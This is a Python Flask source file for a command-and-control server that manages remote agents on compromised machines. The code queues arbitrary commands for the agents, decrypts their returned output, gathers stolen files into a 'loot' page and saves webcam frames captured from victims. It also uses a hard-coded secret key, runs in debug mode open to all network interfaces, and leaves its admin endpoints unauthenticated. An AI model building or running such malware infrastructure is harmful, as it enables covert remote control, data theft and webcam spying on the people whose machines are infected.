import uuid, os, sys ,json
import encrypt, base64 , subprocess

from flask import Flask, render_template, request, jsonify, redirect, url_for , send_from_directory ,send_file
from flask_sqlalchemy import SQLAlchemy
from datetime import datetime , timedelta
from werkzeug.utils import secure_filename

try:
    with open("SERVER_PRIVATE_KEY.txt" , "rb") as key_file:
        SERVER_PRIVATE_KEY = key_file.read()
except Exception as otu:
    print("[!] ERROR: Run keygen.py first to generate the keys!")
    exit()


def resource_path(relative_path):
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")
    return os.path.join(base_path, relative_path)

app = Flask(__name__, template_folder=resource_path("templates"), static_folder=resource_path("static"))
app.secret_key = "mousingj_secret"
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///c2_database.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

class AgentModel(db.Model):
    id = db.Column(db.String, primary_key=True)
    hostname = db.Column(db.String)
    os = db.Column(db.String)
    ip = db.Column(db.String)
    arch = db.Column(db.String)
    pid = db.Column(db.String)
    username = db.Column(db.String, default="Unknown")
    cwd = db.Column(db.String, default="C:\\")
    status = db.Column(db.String, default="offline")
    checkin = db.Column(db.String)
    session_key = db.Column(db.LargeBinary)
    tasks = db.relationship('TaskModel', backref='agent', lazy=True, cascade="all, delete-orphan")

class TaskModel(db.Model):
    id = db.Column(db.String, primary_key=True)
    agent_id = db.Column(db.String, db.ForeignKey('agent_model.id'))
    command = db.Column(db.String)
    output = db.Column(db.String)
    status = db.Column(db.String)
    time = db.Column(db.String)

logs = []

class GlobalSettings(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    beacon_interval = db.Column(db.Integer, default=5)
    jitter = db.Column(db.Integer, default=10) # Percentage
    auto_kill_seconds = db.Column(db.Integer, default=300)
    refresh_rate = db.Column(db.Integer, default=3) # Dashboard polling

def get_config():
    conf = GlobalSettings.query.first()
    if not conf:
        conf = GlobalSettings(id=1)
        db.session.add(conf)
        db.session.commit()
    return conf

@app.route("/")
def index():
    return redirect(url_for("dashboard"))

@app.route("/dashboard")
def dashboard():
    check_dead_agents()
    all_agents = AgentModel.query.all()
    active  = sum(1 for a in all_agents if a.status == "active")
    idle    = sum(1 for a in all_agents if a.status == "idle")
    offline = sum(1 for a in all_agents if a.status == "offline")
    total_tasks = TaskModel.query.count()
    done_tasks  = TaskModel.query.filter_by(status="done").count()
    agents_dict = {a.id: a for a in all_agents}
    return render_template("dashboard.html",
        agents=agents_dict, active=active, idle=idle, offline=offline,
        total_tasks=total_tasks, done_tasks=done_tasks, logs=logs[-20:][::-1])

@app.route("/agents")
def agents_view():
    check_dead_agents()

    all_agents  = AgentModel.query.all()
    agents_dict = {a.id: a for a in all_agents}
    return render_template("agents.html", agents=agents_dict)

@app.route("/agent/<aid>")
def agent_detail(aid):
    agent = db.session.get(AgentModel, aid)
    if not agent:
        return redirect(url_for("agents_view"))
    tasks_list = [
        {"id": t.id, "command": t.command, "output": t.output,
         "status": t.status, "time": t.time}
        for t in agent.tasks
    ]
    return render_template("agent_detail.html", agent=agent, tasks_for_js=tasks_list)

@app.route("/listeners")
def listeners():
    return render_template("listeners.html")

def check_dead_agents():
    agents = AgentModel.query.all()
    now = datetime.now()
    
    for a in agents:
        if a.checkin and a.status == "active":
            try:
                last_seen = datetime.strptime(a.checkin, "%Y-%m-%d %H:%M:%S")
                
                if now - last_seen > timedelta(seconds=20):
                    a.status = "offline"
            except Exception:
                pass
                
    db.session.commit()


@app.route("/api/agent/<aid>/tasks")
def get_agent_tasks(aid):
    check_dead_agents() 
    
    agent = db.session.get(AgentModel, aid)
    current_status = agent.status if agent else "offline"
    
    tasks = TaskModel.query.filter_by(agent_id=aid).all()
    task_list = [
        {"id": t.id, "command": t.command, "output": t.output,
         "status": t.status, "time": t.time}
        for t in tasks
    ]
    
    return jsonify({"status": current_status, "tasks": task_list})

@app.route("/api/task/<aid>", methods=["POST"])
def send_task(aid):
    agent = db.session.get(AgentModel, aid)
    if not agent:
        return jsonify({"error": "Agent not found"}), 404
    data    = request.get_json()
    command = data.get("command", "").strip()
    if not command:
        return jsonify({"error": "Empty command"}), 400
    task_id  = str(uuid.uuid4())[:8].upper()
    new_task = TaskModel(
        id=task_id, agent_id=aid, command=command, output="",
        status="pending", time=datetime.now().strftime("%H:%M:%S")
    )
    db.session.add(new_task)
    db.session.commit()
    log_entry(aid, agent.hostname, command)
    return jsonify({"success": True, "task_id": task_id})


@app.route('/api/loot/latest_webcam')
def get_latest_webcam():
 file_path = os.path.join("loot", "latest_frame.jpg")
    
 if not os.path.exists(file_path):
        return "Waiting for agent to send frame...", 404
        
 try:
        return send_file(file_path, mimetype='image/jpeg')
 
 except Exception as e:
        return str(e), 500
 

@app.route("/api/checkin", methods=["POST"])
def checkin():
    conf = get_config()
    data = request.get_json()
    aid = data.get("id")
    agent = db.session.get(AgentModel, aid)
    
    pending_tasks = TaskModel.query.filter_by(agent_id=aid, status="pending").all()
    
    is_dying = any(t.command == "__kill__" for t in pending_tasks)
    
    if agent:
        agent.hostname = data.get("hostname", agent.hostname)
        agent.os = data.get("os",       agent.os)
        agent.ip = request.remote_addr
        agent.arch = data.get("arch",     agent.arch)
        agent.pid = str(data.get("pid",  agent.pid))
        
        if not is_dying:
            agent.status = "active"
        else:
            agent.status = "offline"
            
        agent.checkin = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        agent.username = data.get("username", agent.username)
        agent.cwd = data.get("cwd", agent.cwd)

    tasks_to_return = [{"id": t.id, "command": t.command} for t in pending_tasks]
    for t in pending_tasks:
        t.status = "sent"
        
    db.session.commit()
    
    return jsonify({
        "tasks": tasks_to_return,
        "global_sleep": conf.beacon_interval,
        "global_jitter": conf.jitter
    })

@app.route("/api/admin/purge_logs", methods=["POST"])
def purge_logs():
    TaskModel.query.delete()
    db.session.commit()
    return jsonify({"success": True})

@app.route("/api/admin/kill_all", methods=["POST"])
def kill_all_agents():
    agents = AgentModel.query.filter(AgentModel.status != "offline").all()
    for a in agents:
        task_id = str(uuid.uuid4())[:8].upper()
        db.session.add(TaskModel(id=task_id, agent_id=a.id, command="__kill__", status="pending"))
    db.session.commit()
    return jsonify({"success": True, "count": len(agents)})

@app.route("/payloads")
def payloads():
    return render_template("payloads.html")

@app.route("/loot")
def loot():
    captured_files = []
    
    if os.path.exists("uploads"):
        for aid in os.listdir("uploads"):
            aid_path = os.path.join("uploads", aid)
            if os.path.isdir(aid_path):
                for filename in os.listdir(aid_path):
                    filepath = os.path.join(aid_path, filename)
                    size_kb = f"{os.path.getsize(filepath) / 1024:.1f} KB"
                    mtime = os.path.getmtime(filepath)
                    date_str = datetime.fromtimestamp(mtime).strftime("%Y-%m-%d %H:%M:%S")
                    
                    captured_files.append({
                        "aid": aid,
                        "filename": filename,
                        "size": size_kb,
                        "date": date_str
                    })
                    
    if os.path.exists("loot"):
        for filename in os.listdir("loot"):
            filepath = os.path.join("loot", filename)
            if os.path.isfile(filepath):
                size_kb = f"{os.path.getsize(filepath) / 1024:.1f} KB"
                mtime = os.path.getmtime(filepath)
                date_str = datetime.fromtimestamp(mtime).strftime("%Y-%m-%d %H:%M:%S")
                
                captured_files.append({
                    "aid": "Webcam/Loot", 
                    "filename": filename,
                    "size": size_kb,
                    "date": date_str
                })
    
    captured_files.sort(key=lambda x: x["date"], reverse=True)
    
    return render_template("loot.html", files=captured_files)

@app.route("/settings")
def settings():
    return render_template("settings.html")

@app.route('/api/register', methods=['POST'])
def register_agent():
    try:
        data = request.get_json()
        agent_id = data['agent_id']
        safe_locked_key = data['aes_key']
        locked_key_bytes = base64.b64decode(safe_locked_key)
        agent_aes_key   = encrypt.decrypt_aes_key_with_rsa(locked_key_bytes, SERVER_PRIVATE_KEY)
        print(f"[+] Agent {agent_id} registered securely.")
        agent = db.session.get(AgentModel, agent_id)
        if not agent:
            agent = AgentModel(id=agent_id, session_key=agent_aes_key)
            db.session.add(agent)
        else:
            agent.session_key = agent_aes_key
        db.session.commit()
        return {"status": "success"}, 200
    except Exception as e:
        print(f"[!] Registration failed: {e}")
        return {"status": "error"}, 400

@app.route('/api/agent/<agent_id>/result', methods=['POST'])
def receive_task_output(agent_id):
    encrypted_bytes = request.data
    agent = db.session.get(AgentModel, agent_id)
    if not agent or not agent.session_key:
        return "Agent key not found", 403
    
    agent_crypto     = encrypt.CryptoManager(agent.session_key)
    clean_json_string = agent_crypto.decrypt(encrypted_bytes)

    if clean_json_string:
        try:
            data = json.loads(clean_json_string)
            task_id = data.get("task_id")
            output = data.get("output", "")
            task = db.session.get(TaskModel, task_id)

            if output.startswith("DATA:IMAGE:"):
                img_data = output.replace("DATA:IMAGE:", "")

                os.makedirs("loot", exist_ok=True) 
                with open("loot/latest_frame.jpg", "wb") as f:
                    f.write(base64.b64decode(img_data))
                output = "[+] Webcam frame saved to server."

            if task:
                task.output = output
                task.status = "done"
                db.session.commit()
                print(f"[+] Decrypted output saved for task {task_id}")

        except json.JSONDecodeError:
            pass
    return "OK", 200


@app.route("/api/stats")
def api_stats():
    check_dead_agents()

    all_agents  = AgentModel.query.all()
    active      = sum(1 for a in all_agents if a.status == "active")
    idle        = sum(1 for a in all_agents if a.status == "idle")
    offline     = sum(1 for a in all_agents if a.status == "offline")
    total_tasks = TaskModel.query.count()
    done_tasks  = TaskModel.query.filter_by(status="done").count()
    pending     = TaskModel.query.filter_by(status="pending").count()
    return jsonify({
        "active":        active,
        "idle":          idle,
        "offline":       offline,
        "total_tasks":   total_tasks,
        "done_tasks":    done_tasks,
        "pending_tasks": pending,
        "log":           logs[-20:],
    })

@app.route("/api/upload/<aid>", methods=["POST"])
def upload_to_agent(aid):
    agent = db.session.get(AgentModel, aid)
    if 'file' not in request.files:
        return jsonify({"success": False, "error": "No file part"}), 400

    file = request.files['file']
    filename = secure_filename(file.filename)
    
    dest_path = request.form.get("dest_path", "").strip()
    
    upload_dir = os.path.join("uploads", aid)
    os.makedirs(upload_dir, exist_ok=True)
    file.save(os.path.join(upload_dir, filename))

    command_str = f"__upload__ {filename}"
    if dest_path:
        command_str += f"::{dest_path}"

    task_id = str(uuid.uuid4())[:8].upper()
    new_task = TaskModel(
        id=task_id, agent_id=aid, command=command_str, output="",
        status="pending", time=datetime.now().strftime("%H:%M:%S")
    )
    db.session.add(new_task)
    db.session.commit()
    
    log_entry(aid, agent.hostname or aid, f"Upload staged: {filename}")
    return jsonify({"success": True})

@app.route("/api/agent/<aid>/download/<filename>")
def agent_fetch_file(aid, filename):
    upload_dir = os.path.join("uploads", aid)
    return send_from_directory(upload_dir, filename)
 
@app.route("/api/agents/<aid>/kill", methods=["POST"])
def kill_agent(aid):
    agent = db.session.get(AgentModel, aid)
    if not agent:
        return jsonify({"error": "Agent not found"}), 404
    task_id  = str(uuid.uuid4())[:8].upper()
    new_task = TaskModel(
        id=task_id, agent_id=aid, command="__kill__", output="",
        status="pending", time=datetime.now().strftime("%H:%M:%S")
    )
    db.session.add(new_task)
    agent.status = "offline"
    db.session.commit()
    log_entry(aid, agent.hostname or aid, "KILL")
    return jsonify({"success": True})

@app.route("/api/agents/<aid>/delete", methods=["POST"])
def delete_agent(aid):
    agent = db.session.get(AgentModel, aid)
    if not agent:
        return jsonify({"error": "Agent not found"}), 404
    db.session.delete(agent)
    db.session.commit()
    return jsonify({"success": True})


def log_entry(aid, hostname, command):
    logs.append({
        "time":     datetime.now().strftime("%H:%M:%S"),
        "agent":    aid,
        "hostname": hostname,
        "command":  command,
    })

if __name__ == "__main__":
    with app.app_context():
        db.create_all()
    app.run(debug=True, host="0.0.0.0", port=5000, use_reloader=False , ssl_context='adhoc')
